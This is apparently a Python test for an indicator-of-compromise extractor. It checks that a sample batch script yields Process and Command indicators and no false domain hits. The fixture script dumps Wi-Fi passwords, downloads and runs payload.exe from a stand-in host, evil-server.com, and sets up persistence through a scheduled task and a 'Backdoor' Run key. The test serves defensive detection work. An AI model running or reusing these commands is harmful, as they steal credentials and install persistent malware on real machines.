"""Verify Python IOC extraction for script/command-based files (wifipassword.bat style)."""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from backend_python.ioc_extractor import extract_iocs

RAW = r'''@echo off
netsh wlan show profiles key=clear
powershell.exe -ExecutionPolicy Bypass -Command (New-Object System.Net.WebClient).DownloadFile('http://evil-server.com/payload.exe','C:\temp\payload.exe')
Start-Process 'C:\temp\payload.exe'
schtasks /create /tn Updater /tr C:\temp\payload.exe /sc onlogon
whoami /all
reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v Backdoor /t REG_SZ /d "C:\temp\payload.exe"
'''

print("=== 1. Extract IOCs from wifipassword.bat-style script ===")
iocs = extract_iocs(RAW)
print(f"Extracted {len(iocs)} IOCs:")
types = {}
for ioc in iocs:
    print(f"  {ioc['type']}: {ioc['value']}")
    types[ioc['type']] = types.get(ioc['type'], 0) + 1

print("\n=== 2. Assertions ===")
proc_types = types.get("Process", 0)
cmd_types = types.get("Command", 0)
print(f"Process IOCs: {proc_types}, Command IOCs: {cmd_types}")

# Verify Process IOCs are captured
processes = [i['value'] for i in iocs if i['type'] == "Process"]
print("Processes:", processes)
assert any("payload.exe" in p for p in processes), "payload.exe should be a Process IOC"

# Verify Command IOCs are captured
commands = [i['value'] for i in iocs if i['type'] == "Command"]
print("Commands:", commands)
assert any("Wi-Fi Credential Harvesting" in c for c in commands), "netsh wlan should be a Command IOC"
assert any("File Download Primitive" in c for c in commands), "DownloadFile should be a Command IOC"
assert any("Persistence via Scheduled Task" in c for c in commands), "schtasks should be a Command IOC"

# Verify NO domain false positives for .exe files
domains = [i['value'] for i in iocs if i['type'] == "Domain"]
print("Domains:", domains)
for bad in ("powershell.exe", "payload.exe", "system.net.webclient"):
    assert bad not in domains, f"FALSE POSITIVE: {bad} should NOT be a Domain"
print("No domain false positives - OK")

print("\n=== RESULT: PASS - Process/Command extraction works, no domain false positives ===")

